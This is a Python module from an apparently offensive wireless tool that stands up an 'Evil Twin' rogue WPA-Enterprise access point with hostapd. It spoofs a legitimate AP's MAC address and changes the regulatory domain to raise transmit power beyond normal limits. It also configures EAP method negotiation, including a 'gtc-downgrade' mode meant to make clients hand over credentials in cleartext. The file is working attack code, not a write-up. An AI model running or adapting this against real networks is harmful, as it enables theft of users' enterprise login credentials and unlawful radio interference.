import subprocess
import os
import time

def detect_monitor_iface(iface):
    try:
        result = subprocess.run(["iwconfig"], capture_output=True, text=True)
        # Check if ifacemon exists
        if f"{iface}mon" in result.stdout:
            return f"{iface}mon"
        # Check if base iface is already monitor
        for block in result.stdout.split('\n\n'):
            if iface in block and "Mode:Monitor" in block:
                return iface
    except Exception:
        pass
    return f"{iface}mon"

def enable_monitor_mode(iface):
    print(f"[*] Enabling monitor mode on {iface}...")
    subprocess.run(["airmon-ng", "check", "kill"], stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL)
    subprocess.run(["airmon-ng", "start", iface], stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL)
    time.sleep(2)
    mon_iface = detect_monitor_iface(iface)
    print(f"[+] Monitor mode active on {mon_iface}")
    return mon_iface

def disable_monitor_mode(iface):
    print(f"[*] Disabling monitor mode on {iface}...")
    subprocess.run(["airmon-ng", "stop", iface], stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL)
    subprocess.run(["systemctl", "restart", "NetworkManager"], stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL)
    print(f"[+] Restored networking.")

def set_tx_power(iface, power=30):
    subprocess.run(["iw", "reg", "set", "BO"], stderr=subprocess.DEVNULL)
    subprocess.run(["iwconfig", iface, "txpower", str(power)], stderr=subprocess.DEVNULL)
    print(f"[+] TX power boosted to {power}dBm")

def clone_mac(iface, bssid):
    subprocess.run(["ip", "link", "set", iface, "down"], stderr=subprocess.DEVNULL)
    subprocess.run(["macchanger", "-m", bssid, iface], stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL)
    subprocess.run(["ip", "link", "set", iface, "up"], stderr=subprocess.DEVNULL)
    print(f"[+] Cloned AP MAC address → {bssid}")

def generate_hostapd_conf(iface, ssid, channel=6, negotiate="balanced", bssid=None):
    if negotiate == "gtc-downgrade":
        eap_user = '*       PEAP,TTLS,TLS,FAST\n"t"*    GTC    [2]\n'
    elif negotiate == "balanced":
        eap_user = '*       PEAP,TTLS,TLS,FAST\n"t"*    GTC,MSCHAPV2,MD5,TTLS-PAP    [2]\n'
    else: # default
        eap_user = '*       PEAP,TTLS,TLS,FAST\n"t"*    MSCHAPV2,MD5    [2]\n'

    with open("/tmp/eapx.eap_user", "w") as f:
        f.write(eap_user)

    base_dir = os.path.dirname(os.path.dirname(os.path.abspath(__file__)))
    cert_dir = os.path.join(base_dir, "certs")

    conf = f"""interface={iface}
driver=nl80211
ssid={ssid}
hw_mode=g
channel={channel}
auth_algs=3
wpa=2
wpa_key_mgmt=WPA-EAP
rsn_pairwise=CCMP
ieee8021x=1
eap_server=1
eap_user_file=/tmp/eapx.eap_user
ca_cert={os.path.join(cert_dir, 'ca.pem')}
server_cert={os.path.join(cert_dir, 'server.pem')}
private_key={os.path.join(cert_dir, 'server.key')}
logger_stdout=-1
logger_stdout_level=0
"""
    if bssid:
        conf = f"bssid={bssid}\n" + conf
        
    conf_path = "/tmp/eapx_hostapd.conf"
    with open(conf_path, "w") as f:
        f.write(conf)

    print(f"[*] Generated hostapd config for '{ssid}' (Mode: {negotiate}) on channel {channel}")
    return conf_path

def launch_ap(iface, ssid, channel=6, negotiate="balanced", bssid=None, boost_tx=True):
    try:
        print("[*] Configuring Evil Twin AP parameters...")
        if boost_tx:
            set_tx_power(iface)

        if bssid:
            clone_mac(iface, bssid)

        conf_path = generate_hostapd_conf(iface, ssid, channel, negotiate, bssid)
        
        print(f"\n[!!!] Launching rogue AP '{ssid}'... Press Ctrl+C to stop it.")
        subprocess.run(["hostapd", conf_path])
    finally:
        print("\n[*] Rogue AP shutdown.")
